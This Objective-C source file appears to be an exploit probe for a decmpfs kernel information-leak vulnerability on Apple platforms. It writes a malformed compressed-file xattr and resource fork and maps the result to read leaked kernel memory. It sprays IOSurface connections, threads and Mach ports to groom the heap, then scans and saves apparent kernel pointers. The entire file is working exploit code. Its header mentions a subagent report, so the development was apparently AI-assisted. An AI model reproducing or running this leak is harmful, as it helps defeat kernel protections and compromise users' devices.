// ProbeDecmpfs.m — CVE-2026-132412 type-10 (Stored) decmpfs leak, v5
//
// v5 (single integrated package):
//   - pointer scan per subagent report: every qword with (q>>48)==0xffff is
//     counted as kernel-like; range-classified into static / heap / kmap
//   - sprays from the LZBITMAP probe: IOSurfaceRootUserClient slab, barrier
//     thread-stack churn, ipc.port zone churn, then leak; re-spray every 16
//   - duplicate-qword analysis (vtable pointers repeat)
//   - saves interesting samples

#import <Foundation/Foundation.h>
#import <fcntl.h>
#import <unistd.h>
#import <errno.h>
#import <string.h>
#import <stdint.h>
#import <stdlib.h>
#import <stdio.h>
#import <pthread.h>
#import <sched.h>
#import <mach/mach.h>
#import <IOKit/IOKitLib.h>
#import <sys/mman.h>
#import <sys/stat.h>
#import <sys/xattr.h>
#import <sys/socket.h>
#import "ProbeLog.h"
#import "Probes.h"

#define DEC_CHUNK 65536u
#define DEC_SIZE  (2u * DEC_CHUNK)

static uint8_t g_rsrc[12 + 17 + 1 + DEC_CHUNK];
static uint8_t g_readbuf[DEC_SIZE];

static const char DEC_MARK[8] = { 'P','I','P','E','M','K','0','1' };

static NSString *DecDocs(void) {
    NSArray *d = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    return d.firstObject ?: NSTemporaryDirectory();
}

// Range classifier.  Return 1=static-image candidate, 2=heap, 3=kernel-map,
// 0=not kernel-like.  Raw criterion (q>>48)==0xffff is counted separately.
static int DecPtrClass(uint64_t q) {
    if (q >= 0xfffffff000000000ULL && q < 0xfffffff400000000ULL) return 1;
    if (q >= 0xfffffe0000000000ULL && q < 0xffffffe000000000ULL) return 3;
    if (q >= 0xffffffde00000000ULL && q < 0xffffffff00000000ULL) return 2;
    return 0;
}

static int DecCountMarker(const uint8_t *p, size_t n) {
    int c = 0;
    for (size_t i = 0; i + 8 <= n; ) {
        if (memcmp(p + i, DEC_MARK, 8) == 0) { c++; i += 8; } else i++;
    }
    return c;
}

// ---------------- sprays (from the LZBITMAP probe) -------------------------

static volatile int g_go = 0;

static void *SprayThreadFn(void *arg) {
    (void)arg;
    while (!g_go) sched_yield();
    return NULL;
}

static int SprayThreads(int n) {
    pthread_t *tids = calloc((size_t)n, sizeof(pthread_t));
    if (!tids) return 0;
    g_go = 0;
    int got = 0;
    for (int i = 0; i < n; i++) {
        if (pthread_create(&tids[got], NULL, SprayThreadFn, NULL) == 0) got++;
    }
    usleep(50000);
    g_go = 1;
    for (int i = 0; i < got; i++) pthread_join(tids[i], NULL);
    free(tids);
    return got;
}

static void SprayPorts(int n) {
    mach_port_t *ports = calloc((size_t)n, sizeof(mach_port_t));
    if (!ports) return;
    int got = 0;
    for (int i = 0; i < n; i++) {
        mach_port_t p = MACH_PORT_NULL;
        if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &p) == KERN_SUCCESS)
            ports[got++] = p;
    }
    for (int i = 0; i < got; i++) mach_port_destroy(mach_task_self(), ports[i]);
    free(ports);
}

static io_service_t g_svc = 0;

static io_service_t SurfaceService(void) {
    if (g_svc) return g_svc;
    CFMutableDictionaryRef m = IOServiceMatching("IOSurfaceRoot");
    if (!m) return 0;
    io_iterator_t it = 0;
    if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS || !it) return 0;
    io_object_t o, first = 0;
    while ((o = IOIteratorNext(it))) { if (!first) first = o; else IOObjectRelease(o); }
    IOObjectRelease(it);
    g_svc = first;
    return first;
}

static int SpraySurfaces(int n) {
    io_service_t svc = SurfaceService();
    if (!svc) return 0;
    int total = 0;
    io_connect_t conns[64];
    for (int base = 0; base < n; base += 64) {
        int batch = n - base; if (batch > 64) batch = 64;
        int got = 0;
        for (int i = 0; i < batch; i++) {
            io_connect_t c = 0;
            if (IOServiceOpen(svc, mach_task_self(), 0, &c) == KERN_SUCCESS) conns[got++] = c;
        }
        for (int i = 0; i < got; i++) IOServiceClose(conns[i]);
        total += got;
    }
    return total;
}

// ---------------- leak rounds -------------------------------------------------

typedef struct {
    const char *phase;
    uint64_t kern_total;
    uint64_t raw_total;
    uint64_t marker_total;
    int saved, klog;
    uint64_t first_s, first_h, first_k;
} DecStats;

static void DecRounds(const char *phase, uint8_t *m, int nloops, NSString *docs, DecStats *st) {
    for (int it = 0; it < nloops; it++) {
        madvise(m, DEC_SIZE, MADV_WILLNEED);
        volatile uint8_t touch = m[DEC_CHUNK];
        (void)touch;

        const uint8_t *leak = m + 16;
        size_t n = DEC_CHUNK - 16;
        uint64_t nz = 0, cs = 0, ch = 0, ck = 0, raw = 0;
        uint64_t firstu[4] = {0,0,0,0};
        for (size_t k = 0; k < n; k++) if (leak[k]) nz++;
        for (size_t k = 0; k + 8 <= n; k += 8) {
            uint64_t q; memcpy(&q, leak + k, 8);
            if ((q >> 48) == 0xffff) raw++;
            int c = DecPtrClass(q);
            if (c == 1) { cs++; if (!st->first_s) st->first_s = q; }
            else if (c == 2) { ch++; if (!st->first_h) st->first_h = q; }
            else if (c == 3) { ck++; if (!st->first_k) st->first_k = q; }
            if (c && firstu[0] == 0) firstu[0] = q;
            else if (c && firstu[0] != q && firstu[1] == 0) firstu[1] = q;
        }
        int mk = DecCountMarker(leak, n);
        int sanity_aa = (m[0] == 0xAA && m[1] == 0xAA && m[15] == 0xAA);
        int sanity_bb = (m[DEC_CHUNK + 1] == 0xBB);
        int own_fill = (leak[0] == 0xBB && leak[1] == 0xBB && leak[2] == 0xBB && leak[3] == 0xBB);

        [[ProbeLog shared] log:@"decmpfs: %s it=%d nz=%llu k=%llu s=%llu h=%llu km=%llu mk=%d aa=%d bb=%d head=%08x",
            phase, it, (unsigned long long)nz, (unsigned long long)raw,
            (unsigned long long)cs, (unsigned long long)ch, (unsigned long long)ck,
            mk, sanity_aa, sanity_bb,
            (unsigned)(leak[0] | leak[1]<<8 | leak[2]<<16 | leak[3]<<24)];

        if (cs + ch + ck > 0 && st->klog < 30) {
            st->klog++;
            [[ProbeLog shared] log:@"decmpfs: %s it=%d ptrs 0x%016llx 0x%016llx", phase, it,
                (unsigned long long)firstu[0], (unsigned long long)firstu[1]];
        }

        st->kern_total += cs + ch + ck;
        st->raw_total += raw;
        st->marker_total += (uint64_t)mk;

        int save = 0;
        if (mk > 0 && st->saved < 30) save = 1;
        if (cs + ch + ck > 0 && st->saved < 20) save = 1;
        if ((!own_fill && nz > 256) && st->saved < 10) save = 1;
        if (save) {
            NSString *fn = [NSString stringWithFormat:@"leak_%s_%02d.bin", phase, it];
            NSData *d = [NSData dataWithBytes:leak length:n];
            if ([d writeToFile:[docs stringByAppendingPathComponent:fn] atomically:YES]) st->saved++;
        }
        msync(m, DEC_SIZE, MS_INVALIDATE);
    }
}

void ProbeDecmpfs(void) {
    NSString *docs = DecDocs();
    NSString *path = [docs stringByAppendingPathComponent:@"decmpfs_leak.bin"];
    const char *p = path.fileSystemRepresentation;

    [[ProbeLog shared] log:@"decmpfs: start path=%@", path];

    uint8_t hdr[16] = { 'f','p','m','c', 10,0,0,0, 0x00,0x00,0x02,0x00, 0,0,0,0 };
    uint32_t table[3] = { 12, 12 + 17, (uint32_t)sizeof(g_rsrc) };
    memcpy(g_rsrc, table, sizeof(table));
    g_rsrc[12] = 0xCC; memset(g_rsrc + 13, 0xAA, 16);
    g_rsrc[29] = 0xCC; memset(g_rsrc + 30, 0xBB, DEC_CHUNK);

    unlink(p);
    int fd = open(p, O_CREAT | O_TRUNC | O_RDWR, 0644);
    if (fd < 0) { [[ProbeLog shared] log:@"decmpfs: open fail errno=%d", errno]; return; }
    int r1 = fsetxattr(fd, "com.apple.decmpfs", hdr, sizeof(hdr), 0, 0);
    int r2 = fsetxattr(fd, "com.apple.ResourceFork", g_rsrc, sizeof(g_rsrc), 0, 0);
    int r3 = fchflags(fd, 0x20);
    [[ProbeLog shared] log:@"decmpfs: xattr decmpfs=%d rsrc=%d chflags=%d", r1, r2, r3];
    if (r1 || r2 || r3) { close(fd); return; }
    close(fd);

    fd = open(p, O_RDONLY);
    if (fd < 0) return;
    ssize_t rn = read(fd, g_readbuf, sizeof(g_readbuf));
    [[ProbeLog shared] log:@"decmpfs: read -> %zd%s", rn, rn <= 0 ? " PATCHED" : " DECODER-ACCEPTED"];
    if (rn <= 0) { close(fd); return; }

    uint8_t *m = mmap(NULL, DEC_SIZE, PROT_READ, MAP_SHARED, fd, 0);
    if (m == MAP_FAILED) { close(fd); return; }

    DecStats st; memset(&st, 0, sizeof st);

    // s0: baseline before any spray
    DecRounds("s0", m, 32, docs, &st);
    [[ProbeLog shared] log:@"decmpfs: phase s0 done kern=%llu raw=%llu saved=%d", st.kern_total, st.raw_total, st.saved];
    st.kern_total = st.raw_total = st.marker_total = 0; st.saved = 0;

    // s1: the LZBITMAP spray set, then leak
    int surf = SpraySurfaces(512);
    int thr  = SprayThreads(384);
    SprayPorts(2048);
    SpraySurfaces(128);
    [[ProbeLog shared] log:@"decmpfs: s1 spray surfaces=%d threads=%d ports=2048", surf, thr];
    DecRounds("s1", m, 64, docs, &st);
    [[ProbeLog shared] log:@"decmpfs: phase s1 done kern=%llu raw=%llu saved=%d", st.kern_total, st.raw_total, st.saved];
    st.kern_total = st.raw_total = st.marker_total = 0; st.saved = 0;

    // s2: re-spray every 16 rounds, 4 blocks
    for (int b = 0; b < 4; b++) {
        SprayThreads(128);
        SprayPorts(512);
        SpraySurfaces(128);
        char ph[8]; snprintf(ph, sizeof ph, "s2%d", b);
        DecRounds(ph, m, 32, docs, &st);
        [[ProbeLog shared] log:@"decmpfs: phase %s done kern=%llu raw=%llu saved=%d", ph, st.kern_total, st.raw_total, st.saved];
        st.kern_total = st.raw_total = st.marker_total = 0; st.saved = 0;
    }

    [[ProbeLog shared] log:@"decmpfs: summary first_s=0x%016llx first_h=0x%016llx first_k=0x%016llx",
        (unsigned long long)st.first_s, (unsigned long long)st.first_h, (unsigned long long)st.first_k];

    munmap(m, DEC_SIZE);
    close(fd);
    [[ProbeLog shared] log:@"decmpfs: done"];
}
